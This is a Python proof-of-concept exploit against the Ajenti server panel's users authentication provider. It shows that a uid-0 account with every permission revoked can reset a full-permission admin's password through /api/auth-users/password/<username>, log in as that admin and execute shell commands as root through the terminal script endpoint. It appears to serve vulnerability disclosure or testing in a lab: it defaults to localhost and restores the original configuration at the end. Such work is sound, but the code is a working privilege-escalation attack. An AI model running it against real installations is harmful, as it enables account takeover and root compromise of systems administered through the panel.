#!/usr/bin/env python3
"""Authorization-bypass probe: POST /api/auth-users/password/<username> only
checks the worker UID, not any panel permission. A users-provider account with
uid 0 but every permission revoked can change another account's password,
log in as that (full-permission) account and execute commands as root.

Restores the original users/provider configuration at the end.
"""
import json
import os
import sys
import time

import requests

BASE = os.environ.get('AJENTI_BASE', 'http://127.0.0.1:24142')
ROOT_USER = os.environ.get('AJENTI_ROOT_USER', 'root')
ROOT_PASS = os.environ.get('AJENTI_ROOT_PASS', 'AjentiRootPass!2026')
RESTRICTED = 'ajentirestricted'
RESTRICTED_PASS = 'AjentiRestrictedPass!2026'
ADMIN = 'ajentiadmin'
ADMIN_PASS = 'AjentiAdminPass!2026'
TAKEOVER_PASS = 'AjentiTakenOverPass!2026'

def sess():
    s = requests.Session()
    s.trust_env = False
    return s

def show(label, r, limit=1500):
    print(f'--- {label}: HTTP {r.status_code}')
    print('headers:', {k: v for k, v in r.headers.items() if k.lower() in
                        ('set-cookie', 'x-auth-identity', 'content-type', 'x-worker-name')})
    print('body:', r.text[:limit])
    return r

def main():
    root = sess()
    r = root.post(BASE + '/api/core/auth', json={'mode': 'normal', 'username': ROOT_USER, 'password': ROOT_PASS})
    show('root login', r)
    if r.json().get('success') is not True:
        return 2
    cfg = root.get(BASE + '/api/core/config').json()
    original_users = root.get(BASE + '/api/auth-users/config').json()
    permissions = root.get(BASE + '/api/core/permissions').json()
    denied_perms = {p['id']: False for p in permissions}
    print('restricted permission map: all', len(denied_perms), 'set false')

    try:
        users_payload = {'users': {
            ADMIN: {'email': 'admin@lab.local', 'uid': 0, 'permissions': {}},
            RESTRICTED: {'email': 'restricted@lab.local', 'uid': 0, 'permissions': denied_perms},
        }}
        show('create admin + restricted users', root.post(BASE + '/api/auth-users/config', json=users_payload), 300)
        show('set admin password', root.post(BASE + '/api/auth-users/password/' + ADMIN,
                                            data=ADMIN_PASS.encode()), 200)
        show('set restricted password', root.post(BASE + '/api/auth-users/password/' + RESTRICTED,
                                                 data=RESTRICTED_PASS.encode()), 200)
        new_auth = dict(cfg['auth'])
        new_auth['provider'] = 'users'
        show('switch provider to users', root.post(BASE + '/api/core/config', json={'auth': new_auth}), 300)
        time.sleep(1)

        restricted = sess()
        show('restricted login', restricted.post(BASE + '/api/core/auth',
              json={'mode': 'normal', 'username': RESTRICTED, 'password': RESTRICTED_PASS}))
        show('restricted identity', restricted.get(BASE + '/api/core/identity'), 500)

        # Show that this account has no permissions at all.
        show('denied auth-users/config read', restricted.get(BASE + '/api/auth-users/config'))
        show('denied core/config read', restricted.get(BASE + '/api/core/config'))
        show('denied terminal/script', restricted.post(BASE + '/api/terminal/script', json={'script': 'id'}))
        show('denied terminal/create', restricted.post(BASE + '/api/terminal/create', json={'command': 'id'}))
        show('denied services/do', restricted.post(BASE + '/api/services/do/start/sysv/cron'))
        show('denied filesystem/write', restricted.post(
            BASE + '/api/filesystem/write/%2Ftmp%2Faj_no_permission?encoding=utf-8', data=b'x'))

        # Baseline: this account's credentials work before the exploit.
        baseline = sess()
        show('baseline admin login', baseline.post(BASE + '/api/core/auth',
              json={'mode': 'normal', 'username': ADMIN, 'password': ADMIN_PASS}))

        # Exploit: the endpoint only checks os.getuid() == 0.
        show('EXPLOIT set admin password', restricted.post(
            BASE + '/api/auth-users/password/' + ADMIN, data=TAKEOVER_PASS.encode()))

        admin = sess()
        r = None
        for attempt in range(1, 6):
            time.sleep(1)
            r = admin.post(BASE + '/api/core/auth',
                           json={'mode': 'normal', 'username': ADMIN, 'password': TAKEOVER_PASS})
            show(f'login as taken-over admin attempt {attempt}', r)
            if r.json().get('success') is True:
                break
        show('login with old admin password (must fail)', sess().post(BASE + '/api/core/auth',
              json={'mode': 'normal', 'username': ADMIN, 'password': ADMIN_PASS}))
        show('admin identity', admin.get(BASE + '/api/core/identity'), 700)
        r = admin.post(BASE + '/api/terminal/script',
                       json={'script': 'id; hostname; echo AUTH_USERS_PASSWORD_TAKEOVER'})
        show('admin root command execution', r)
        print('ADMIN SCRIPT OUTPUT:', r.text[:1000])
    except Exception as e:
        print('EXCEPTION:', repr(e))
        return 4
    finally:
        try:
            show('restore users.yml', root.post(BASE + '/api/auth-users/config', json=original_users), 300)
        except Exception as e:
            print('restore users error', repr(e))
        try:
            show('restore provider', root.post(BASE + '/api/core/config', json={'auth': cfg['auth']}), 300)
        except Exception as e:
            print('restore provider error', repr(e))
    return 0

if __name__ == '__main__':
    sys.exit(main())
